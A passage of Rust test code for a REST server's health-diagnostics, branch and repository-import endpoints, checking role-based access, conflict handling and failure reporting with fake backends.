        let remote_state = AppState::new(
            remote_cfg,
            Arc::clone(&state.auth),
            Arc::clone(&state.registry),
            Arc::clone(&state.metrics),
        );
        let remote_app = routes().with_state(remote_state);
        let (unauth_status, _) =
            send(&remote_app, "GET", "/v1/health/diagnostics", None, None).await;
        assert_eq!(unauth_status, StatusCode::UNAUTHORIZED);
        let (auth_status, auth_body) = send(
            &remote_app,
            "GET",
            "/v1/health/diagnostics",
            Some(&reader),
            None,
        )
        .await;
        assert_eq!(auth_status, StatusCode::OK, "{auth_body}");
        assert_eq!(auth_body["repos"]["total"], 1);

        // A failed auto-sync status file surfaces in `repos.failed_syncs` and degrades status.
        let mut entry = state.registry.get_entry("alpha").unwrap();
        entry.auto_sync_secs = Some(60);
        let status_file = crate::auto_sync::status_path(&entry);
        std::fs::write(
            &status_file,
            r#"{"last_attempt_ms":1,"outcome":"error","stage":"fetch","error":"network timeout"}"#,
        )
        .unwrap();
        let _ = state.registry.unregister_repo("alpha");
        state.registry.register_repo(entry).unwrap();
        let (deg_status, deg_body) =
            send(&app, "GET", "/v1/health/diagnostics", Some(&reader), None).await;
        assert_eq!(deg_status, StatusCode::OK, "{deg_body}");
        assert_eq!(deg_body["status"], "degraded");
        assert_eq!(deg_body["repos"]["degraded"], 1);
        assert_eq!(deg_body["repos"]["failed_syncs"][0]["repo_id"], "alpha");
        assert_eq!(
            deg_body["repos"]["failed_syncs"][0]["error"],
            "network timeout"
        );
    }
}

#[cfg(test)]
mod branch_route_tests {
    //! `GET` / `POST /v1/repos/{repo}/branches` and `DELETE .../branches/{*name}` routing and
    //! role checks against a minimal fake backend.
    use super::*;
    use axum::body::Body;
    use axum::http::Request;
    use http_body_util::BodyExt;
    use std::sync::Mutex;
    use tower::ServiceExt;

    #[derive(Debug, Clone, Default)]
    struct BranchFake(Arc<Mutex<Vec<(String, Value)>>>);

    impl BranchFake {
        fn calls(&self) -> Vec<(String, Value)> {
            self.0.lock().unwrap().clone()
        }
    }

    fn claims(agent_id: &str, role: Role) -> AgentClaims {
        AgentClaims {
            agent_id: agent_id.to_string(),
            role,
            repos: vec!["alpha".to_string()],
            allow_paths: Vec::new(),
            deny_paths: Vec::new(),
            allow_protected: false,
        }
    }

    impl RestBackend for BranchFake {
        fn authenticate(&self, bearer_token: &str) -> Option<AgentClaims> {
            match bearer_token {
                "reader-tok" => Some(claims("reader", Role::Read)),
                "committer-tok" => Some(claims("agent-a", Role::Commit)),
                _ => None,
            }
        }

        fn readiness(&self) -> Result<Readiness, RestError> {
            Ok(Readiness {
                repo_count: 1,
                token_count: 2,
            })
        }

        fn list_repos(&self) -> Vec<RepoSummary> {
            Vec::new()
        }

        fn register_repo(&self, _request: &RegisterRepoRequest) -> Result<RepoSummary, RestError> {
            Err(RestError::forbidden("not in this fake"))
        }

        fn call_tool(
            &self,
            _repo_id: &str,
            _claims: &AgentClaims,
            tool: &str,
            params: &Value,
        ) -> Result<Value, RestError> {
            self.0
                .lock()
                .unwrap()
                .push((tool.to_string(), params.clone()));
            match params.get("name").and_then(Value::as_str) {
                Some("main") => Err(RestError::from_tool_error(
                    "refusing to delete protected ref `main`",
                )),
                Some("proto/dup") => Err(RestError::from_tool_error(
                    "branch `proto/dup` already exists at c1 (conflict: create_branch never moves an existing ref)",
                )),
                Some("proto/gone") => {
                    Err(RestError::from_tool_error("branch not found: proto/gone"))
                }
                _ => Ok(json!({ "tool": tool, "echo": params })),
            }
        }

        fn begin_tx(
            &self,
            _repo_id: &str,
            _claims: &AgentClaims,
            _request: &BeginTxRequest,
        ) -> Result<DurableTxMeta, RestError> {
            Err(RestError::forbidden("not in this fake"))
        }

        fn get_tx(&self, _repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            Err(RestError::not_found(format!(
                "transaction not found: {tx_id}"
            )))
        }

        fn heartbeat_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            self.get_tx(repo_id, tx_id)
        }

        fn abort_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            self.get_tx(repo_id, tx_id)
        }
    }

    async fn send(
        app: &Router,
        method: &str,
        uri: &str,
        token: Option<&str>,
        body: Option<&str>,
    ) -> (StatusCode, Value) {
        let mut request = Request::builder().method(method).uri(uri);
        if let Some(token) = token {
            request = request.header(header::AUTHORIZATION, format!("Bearer {token}"));
        }
        if body.is_some() {
            request = request.header(header::CONTENT_TYPE, "application/json");
        }
        let body = body.map_or_else(Body::empty, |b| Body::from(b.to_string()));
        let response = app
            .clone()
            .oneshot(request.body(body).unwrap())
            .await
            .unwrap();
        let status = response.status();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    #[tokio::test]
    async fn branch_routes_enforce_roles_and_keep_slashes_in_names() {
        let fake = BranchFake::default();
        let app = router::<BranchFake>().with_state(fake.clone());
        let base = "/v1/repos/alpha/branches";

        // Read role lists; anonymous callers are 401.
        let (status, _) = send(&app, "GET", base, None, None).await;
        assert_eq!(status, StatusCode::UNAUTHORIZED);
        let (status, body) = send(&app, "GET", base, Some("reader-tok"), None).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["tool"], "list_branches");

        // Create / delete need Commit.
        let create = r#"{"name":"proto/experiment","from_ref":"main"}"#;
        let (status, _) = send(&app, "POST", base, Some("reader-tok"), Some(create)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        let (status, body) = send(&app, "POST", base, Some("committer-tok"), Some(create)).await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(
            body["result"]["echo"],
            json!({ "name": "proto/experiment", "from_ref": "main" })
        );
        let (status, _) = send(&app, "POST", base, Some("committer-tok"), Some("")).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "body is required");
        let (status, _) = send(
            &app,
            "POST",
            base,
            Some("committer-tok"),
            Some(r#"{"name":"x","bogus":1}"#),
        )
        .await;
        assert_eq!(
            status,
            StatusCode::BAD_REQUEST,
            "unknown fields are refused"
        );
        let (status, _) = send(
            &app,
            "POST",
            base,
            Some("committer-tok"),
            Some(r#"{"name":"proto/dup"}"#),
        )
        .await;
        assert_eq!(status, StatusCode::CONFLICT);

        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/experiment"),
            Some("reader-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        let (status, body) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/experiment"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(
            body["result"]["echo"],
            json!({ "name": "proto/experiment" })
        );
        let (status, body) = send(
            &app,
            "DELETE",
            &format!("{base}/proto%2Fencoded"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["echo"], json!({ "name": "proto/encoded" }));
        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/main"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "main is protected");
        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/gone"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);

        let tools: Vec<String> = fake.calls().into_iter().map(|(t, _)| t).collect();
        assert_eq!(
            tools,
            [
                "list_branches",
                "create_branch",
                "create_branch",
                "delete_branch",
                "delete_branch",
                "delete_branch",
                "delete_branch",
            ],
            "refused calls never reach the backend"
        );
    }
}

#[cfg(test)]
mod import_route_tests {
    use super::*;
    use crate::repo_backend::ImportTracker;
    use axum::body::Body;
    use axum::http::Request;
    use http_body_util::BodyExt;
    use std::collections::BTreeMap;
    use std::path::Path;
    use std::sync::{Condvar, Mutex};
    use std::time::Duration;
    use tower::ServiceExt;

    /// Fresh per-test dir holding the existing roots `ok/`, `slow/` and `broken/` (repo roots are
    /// canonicalized, so they must exist).
    fn roots(name: &str) -> PathBuf {
        let dir = std::env::temp_dir()
            .join("sace-rest-import-roots")
            .join(format!("{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        for sub in ["ok", "slow", "broken"] {
            std::fs::create_dir_all(dir.join(sub)).unwrap();
        }
        std::fs::canonicalize(dir).unwrap()
    }

    /// `POST /v1/repos` body importing `root/<sub>` as `repo_id`.
    fn import_body(repo_id: &str, root: &Path, sub: &str, flag: &str) -> String {
        json!({ "repo_id": repo_id, "repo_root": root.join(sub), flag: true }).to_string()
    }

    /// Fake backend whose `import_repo` for root `.../slow` blocks until [`ImportFake::release`]
    /// and fails for `.../broken`.
    #[derive(Clone)]
    struct ImportFake {
        tokens: Arc<BTreeMap<String, AgentClaims>>,
        repos: Arc<Mutex<Vec<RepoSummary>>>,
        tracker: Option<Arc<ImportTracker>>,
        gate: Arc<(Mutex<bool>, Condvar)>,
    }

    impl ImportFake {
        fn new(with_tracker: bool) -> Self {
            let claims = |agent: &str, role| AgentClaims {
                agent_id: agent.to_string(),
                role,
                repos: vec!["*".to_string()],
                allow_paths: Vec::new(),
                deny_paths: Vec::new(),
                allow_protected: false,
            };
            let tokens = [
                ("admin-tok", claims("admin", Role::Admin)),
                ("reader-tok", claims("reader", Role::Read)),
            ]
            .into_iter()
            .map(|(t, c)| (t.to_string(), c))
            .collect();
            let clock: Arc<dyn sace_engine::Clock> = Arc::new(sace_engine::SimClock::new(1_000));
            Self {
                tokens: Arc::new(tokens),
                repos: Arc::new(Mutex::new(vec![RepoSummary {
                    auto_sync: None,
                    repo_id: "alpha".to_string(),
                    db_path: "/data/alpha.sace.db".to_string(),
                    repo_root: None,
                }])),
                tracker: with_tracker.then(|| Arc::new(ImportTracker::new(clock))),
                gate: Arc::new((Mutex::new(false), Condvar::new())),
            }
        }

        fn release(&self) {
            let (open, cv) = &*self.gate;
            *open.lock().unwrap() = true;
            cv.notify_all();
        }

        fn registered(&self, repo_id: &str) -> bool {
            self.repos
                .lock()
                .unwrap()
                .iter()
                .any(|r| r.repo_id == repo_id)
        }
    }

    impl RestBackend for ImportFake {
        fn authenticate(&self, bearer_token: &str) -> Option<AgentClaims> {
            self.tokens.get(bearer_token).cloned()
        }

        fn readiness(&self) -> Result<Readiness, RestError> {
            Ok(Readiness {
                repo_count: self.repos.lock().unwrap().len(),
                token_count: self.tokens.len(),
            })
        }

        fn list_repos(&self) -> Vec<RepoSummary> {
            self.repos.lock().unwrap().clone()
        }

        fn register_repo(&self, request: &RegisterRepoRequest) -> Result<RepoSummary, RestError> {
            if self.registered(&request.repo_id) {
                return Err(RestError::conflict("repo already registered"));
            }
            let repo = RepoSummary {
                auto_sync: None,
                repo_id: request.repo_id.clone(),
                db_path: format!("/data/{}.sace.db", request.repo_id),
                repo_root: request.repo_root.as_ref().map(|p| p.display().to_string()),
            };
            self.repos.lock().unwrap().push(repo.clone());
            Ok(repo)
        }

        fn import_tracker(&self) -> Option<Arc<ImportTracker>> {
            self.tracker.clone()
        }

        fn import_repo(
            &self,
            request: &RegisterRepoRequest,
            agent_id: &str,
        ) -> Result<ImportSummary, RestError> {
            assert_eq!(agent_id, "admin", "the import is authored by the caller");
            let root = request.repo_root.clone().unwrap_or_default();
            assert!(root.is_absolute(), "roots reach the backend canonicalized");
            let leaf = root
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or_default();
            if leaf == "slow" {
                let (open, cv) = &*self.gate;
                let guard = open.lock().unwrap();
                let (_guard, timeout) = cv
                    .wait_timeout_while(guard, Duration::from_secs(10), |open| !*open)
                    .unwrap();
                assert!(!timeout.timed_out(), "gate never released");
            }
            if leaf == "broken" {
                return Err(RestError::new(
                    StatusCode::UNPROCESSABLE_ENTITY,
                    "import_failed",
                    "language adapter error: cannot list `broken`",
                ));
            }
            self.register_repo(request)?;
            Ok(ImportSummary {
                symbols: 7,
                containers: 3,
                commit_id: format!("c_root_{}", request.repo_id),
            })
        }

        fn call_tool(
            &self,
            repo_id: &str,
            _claims: &AgentClaims,
            tool: &str,
            _params: &Value,
        ) -> Result<Value, RestError> {
            Ok(json!({ "repo": repo_id, "tool": tool }))
        }

        fn begin_tx(
            &self,
            _repo_id: &str,
            _claims: &AgentClaims,
            _request: &BeginTxRequest,
        ) -> Result<DurableTxMeta, RestError> {
            Err(RestError::not_found("no txs here"))
        }

        fn get_tx(&self, _repo_id: &str, _tx_id: &str) -> Result<DurableTxMeta, RestError> {
            Err(RestError::not_found("no txs here"))
        }

        fn heartbeat_tx(&self, _repo_id: &str, _tx_id: &str) -> Result<DurableTxMeta, RestError> {
            Err(RestError::not_found("no txs here"))
        }

        fn abort_tx(&self, _repo_id: &str, _tx_id: &str) -> Result<DurableTxMeta, RestError> {
            Err(RestError::not_found("no txs here"))
        }
    }

    async fn send<S: Clone + Send + Sync + 'static>(
        app: &Router<S>,
        state: &S,
        method: &str,
        uri: &str,
        token: &str,
        body: Option<&str>,
    ) -> (StatusCode, Value)
    where
        Router<S>: Clone,
    {
        let request = Request::builder()
            .method(method)
            .uri(uri)
            .header(header::AUTHORIZATION, format!("Bearer {token}"))
            .body(body.map_or_else(Body::empty, |b| Body::from(b.to_string())))
            .unwrap();
        let response = app
            .clone()
            .with_state(state.clone())
            .oneshot(request)
            .await
            .unwrap();
        let status = response.status();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    async fn wait_for_state<S: Clone + Send + Sync + 'static>(
        app: &Router<S>,
        state: &S,
        repo: &str,
        token: &str,
        want: &str,
    ) -> Value {
        for _ in 0..1_000 {
            let uri = format!("/v1/repos/{repo}/import-status");
            let (status, body) = send(app, state, "GET", &uri, token, None).await;
            assert_eq!(status, StatusCode::OK, "{body}");
            if body["import"]["state"] == want {
                return body;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        panic!("import of `{repo}` never reached `{want}`");
    }

    #[tokio::test]
    async fn sync_import_returns_counts_and_records_status() {
        let root = roots("sync");
        let fake = ImportFake::new(true);
        let app = router::<ImportFake>();
        let payload = import_body("gamma", &root, "ok", "import");
        let (status, body) = send(
            &app,
            &fake,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(body["imported"], json!(true));
        assert_eq!(body["symbols"], json!(7));
        assert_eq!(body["containers"], json!(3));
        assert_eq!(body["commit_id"], json!("c_root_gamma"));
        assert_eq!(body["status_url"], json!("/v1/repos/gamma/import-status"));
        assert!(fake.registered("gamma"));

        // Re-importing (any ASCII case) a registered repo is a conflict before any import runs.
        for dup in ["gamma", "GAMMA"] {
            let payload = import_body(dup, &root, "ok", "import");
            let (status, body) = send(
                &app,
                &fake,
                "POST",
                "/v1/repos",
                "admin-tok",
                Some(&payload),
            )
            .await;
            assert_eq!(status, StatusCode::CONFLICT, "{dup}: {body}");
        }
        assert!(fake.tracker.as_ref().unwrap().status("GAMMA").is_none());

        let (status, body) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/gamma/import-status",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["import"]["state"], json!("succeeded"));
        assert_eq!(body["import"]["symbols"], json!(7));
        assert_eq!(body["import"]["commit_id"], json!("c_root_gamma"));

        let (status, body) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/never/import-status",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{body}");
    }

    #[tokio::test]
    async fn failed_import_is_reported_and_never_registered() {
        let root = roots("failed");
        let fake = ImportFake::new(true);
        let app = router::<ImportFake>();
        let payload = import_body("bad", &root, "broken", "import");
        let (status, body) = send(
            &app,
            &fake,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["error"]["code"], json!("import_failed"));
        assert!(!fake.registered("bad"));
        let (_, body) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/bad/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(body["import"]["state"], json!("failed"));
        assert!(body["import"]["error"].as_str().unwrap().contains("broken"));
        assert!(body["import"].get("commit_id").is_none());

        // Bad requests are refused before any import is tracked.
        let ok_root = root.join("ok");
        let missing_root = root.join("missing");
        for (token, payload, want) in [
            (
                "admin-tok",
                json!({ "repo_id": "x", "import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": "relative/dir", "import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": missing_root, "async_import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": ok_root, "import": "yes" }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "reader-tok",
                json!({ "repo_id": "x", "repo_root": ok_root, "import": true }),
                StatusCode::FORBIDDEN,
            ),
        ] {
            let payload = payload.to_string();
            let (status, body) =
                send(&app, &fake, "POST", "/v1/repos", token, Some(&payload)).await;
            assert_eq!(status, want, "{payload}: {body}");
        }
        let (status, _) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/x/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);
    }

    #[tokio::test]
    async fn async_import_answers_202_and_never_blocks_other_repos() {
        let root = roots("async");
        let fake = ImportFake::new(true);
        let app = router::<ImportFake>();
        let payload = import_body("big", &root, "slow", "async_import");
        let (status, body) = send(
            &app,
            &fake,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        assert_eq!(body["imported"], json!(false));
        assert_eq!(body["state"], json!("running"));
        assert_eq!(body["status_url"], json!("/v1/repos/big/import-status"));

        let body = wait_for_state(&app, &fake, "big", "reader-tok", "running").await;
        assert!(body["import"].get("finished_at_ms").is_none());
        assert!(!fake.registered("big"), "not registered while importing");

        // Other repos keep serving while the import is parked on the blocking pool.
        let (status, body) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/alpha/head",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["repo"], json!("alpha"));

        // The running import owns the id: a second import or plain register is refused.
        for payload in [
            import_body("big", &root, "ok", "import"),
            import_body("big", &root, "ok", "async_import"),
            json!({ "repo_id": "big" }).to_string(),
        ] {
            let (status, body) = send(
                &app,
                &fake,
                "POST",
                "/v1/repos",
                "admin-tok",
                Some(&payload),
            )
            .await;
            assert_eq!(status, StatusCode::CONFLICT, "{payload}: {body}");
        }

        fake.release();
        let body = wait_for_state(&app, &fake, "big", "reader-tok", "succeeded").await;
        assert_eq!(body["import"]["symbols"], json!(7));
        assert_eq!(body["import"]["containers"], json!(3));
        assert_eq!(body["import"]["commit_id"], json!("c_root_big"));
        assert!(body["import"]["finished_at_ms"].is_u64());
        assert!(fake.registered("big"));
    }

    #[tokio::test]
    async fn backends_without_import_support_answer_501() {
        let root = roots("unsupported");
        let fake = ImportFake::new(false);
        let app = router::<ImportFake>();
        let payload = import_body("g", &root, "ok", "import");
        let (status, body) = send(
            &app,
            &fake,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::NOT_IMPLEMENTED, "{body}");
        assert!(!fake.registered("g"));
        let (status, _) = send(
            &app,
            &fake,
            "GET",
            "/v1/repos/g/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_IMPLEMENTED);
        // Plain registration is unaffected.
        let (status, _) = send(
            &app,
            &fake,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(r#"{"repo_id":"g"}"#),
        )
        .await;
        assert_eq!(status, StatusCode::CREATED);
    }

    /// Real `AppState` whose registry imports with the builtin config adapter, an admin token, a
    /// source tree holding two config files and a tree `bad/` the adapter cannot list.
    #[cfg(unix)]
    fn real_state(name: &str) -> (AppState, String, PathBuf, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir()
            .join("sace-rest-import-tests")
            .join(format!("{name}-{}", std::process::id()));
        let locked = dir.join("bad").join("locked");
        if locked.exists() {
            std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&locked).unwrap();
        std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
        let src = dir.join("src");
        std::fs::create_dir_all(&src).unwrap();
        std::fs::write(src.join("app.toml"), "[server]\nport = 8080\n").unwrap();
        std::fs::write(src.join("settings.json"), "{\"debug\": true}\n").unwrap();
        let clock: Arc<dyn sace_engine::Clock> =
            Arc::new(sace_engine::SimClock::new(1_700_000_000_000));
        let mut config = crate::registry::RegistryConfig::new(dir.join("data"));
        config.default_adapters = vec![("config".to_string(), vec!["builtin".to_string()])];
        let registry = crate::registry::RepoRegistry::open(config, clock).unwrap();
        let state = AppState::new(
            crate::ServerConfig::default(),
            Arc::new(crate::auth::TokenStore::new()),
            Arc::new(registry),
            Arc::new(crate::metrics::ServerMetrics::new()),
        );
        let token = state
            .auth
            .mint_token("admin", Role::Admin, vec!["*".to_string()])
            .unwrap()
            .token;
        (state, token, src, dir.join("bad"))
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn app_state_imports_sync_and_async_and_fails_closed() {
        let (state, token, src, bad) = real_state("real");
        let app = routes();
        let payload = json!({ "repo_id": "cfg", "repo_root": src, "import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(body["containers"], json!(2));
        assert!(body["symbols"].as_u64().unwrap() >= 2, "{body}");
        let commit_id = body["commit_id"].as_str().unwrap().to_string();
        let (status, body) = send(&app, &state, "GET", "/v1/repos/cfg/head", &token, None).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert!(body.to_string().contains(&commit_id), "{body}");

        // Re-importing a registered repo is a conflict, never a second root commit.
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::CONFLICT, "{body}");

        let payload =
            json!({ "repo_id": "cfg2", "repo_root": src, "async_import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        let body = wait_for_state(&app, &state, "cfg2", &token, "succeeded").await;
        assert_eq!(body["import"]["containers"], json!(2));
        assert!(state.registry.get_entry("cfg2").is_some());

        // A failing async import ends `failed`, unregistered and with no DB left behind.
        let payload =
            json!({ "repo_id": "gone", "repo_root": bad, "async_import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        let body = wait_for_state(&app, &state, "gone", &token, "failed").await;
        assert!(
            body["import"]["error"].as_str().unwrap().contains("locked"),
            "{body}"
        );
        assert!(state.registry.get_entry("gone").is_none());
        assert!(!state.registry.db_path_for("gone").unwrap().exists());
        let (status, _) = send(&app, &state, "GET", "/v1/repos", &token, None).await;
        assert_eq!(status, StatusCode::OK);

        // The synchronous path maps the adapter failure to 422.
        let payload = json!({ "repo_id": "gone", "repo_root": bad, "import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["error"]["code"], json!("import_failed"));
        assert!(state.registry.get_entry("gone").is_none());
        assert!(!state.registry.db_path_for("gone").unwrap().exists());
        // A root that does not exist is rejected up front (400), never tracked.
        let payload =
            json!({ "repo_id": "nope", "repo_root": src.join("missing"), "async_import": true })
                .to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
        assert!(state.imports.status("nope").is_none());
    }
}

mod upload_stream;
